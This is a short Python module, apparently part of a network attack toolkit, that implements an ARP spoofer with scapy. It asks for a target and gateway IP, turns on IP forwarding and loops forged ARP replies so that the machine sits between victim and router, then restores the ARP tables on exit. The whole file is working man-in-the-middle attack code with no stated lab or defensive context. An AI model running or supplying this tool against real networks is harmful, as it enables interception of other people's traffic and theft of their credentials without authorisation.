import time
import subprocess
import scapy.all as scapy
from utils.network_utils import get_mac

def restore(destination_ip, source_ip, destination_mac, source_mac):
    packet = scapy.ARP(op=2, psrc=source_ip, hwsrc=source_mac, pdst=destination_ip, hwdst=destination_mac)
    scapy.send(packet, count=4, verbose=False)

def run_arp_spoofer():
    print("\n--- ARP Spoofer Module ---")
    target_ip = input("Enter Target IP: ")
    router_ip = input("Enter Router/Gateway IP: ")
    
    target_mac = get_mac(target_ip)
    router_mac = get_mac(router_ip)
    
    if not target_mac or not router_mac:
        print("[-] Could not resolve MAC addresses. Check your IPs.")
        return

    # Enable IP forwarding
    subprocess.run("echo 1 > /proc/sys/net/ipv4/ip_forward", shell=True)
    print("[+] IP forwarding enabled. Press Ctrl+C to stop and restore network.")

    try:
        while True:
            # Spoof target
            packet1 = scapy.ARP(op=2, psrc=router_ip, pdst=target_ip, hwdst=target_mac)
            scapy.send(packet1, verbose=False)
            # Spoof router
            packet2 = scapy.ARP(op=2, psrc=target_ip, pdst=router_ip, hwdst=router_mac)
            scapy.send(packet2, verbose=False)
            time.sleep(2)
    except KeyboardInterrupt:
        print("\n[+] Restoring ARP tables...")
        restore(target_ip, router_ip, target_mac, router_mac)
        restore(router_ip, target_ip, router_mac, target_mac)
        subprocess.run("echo 0 > /proc/sys/net/ipv4/ip_forward", shell=True)
        print("[+] Network restored.")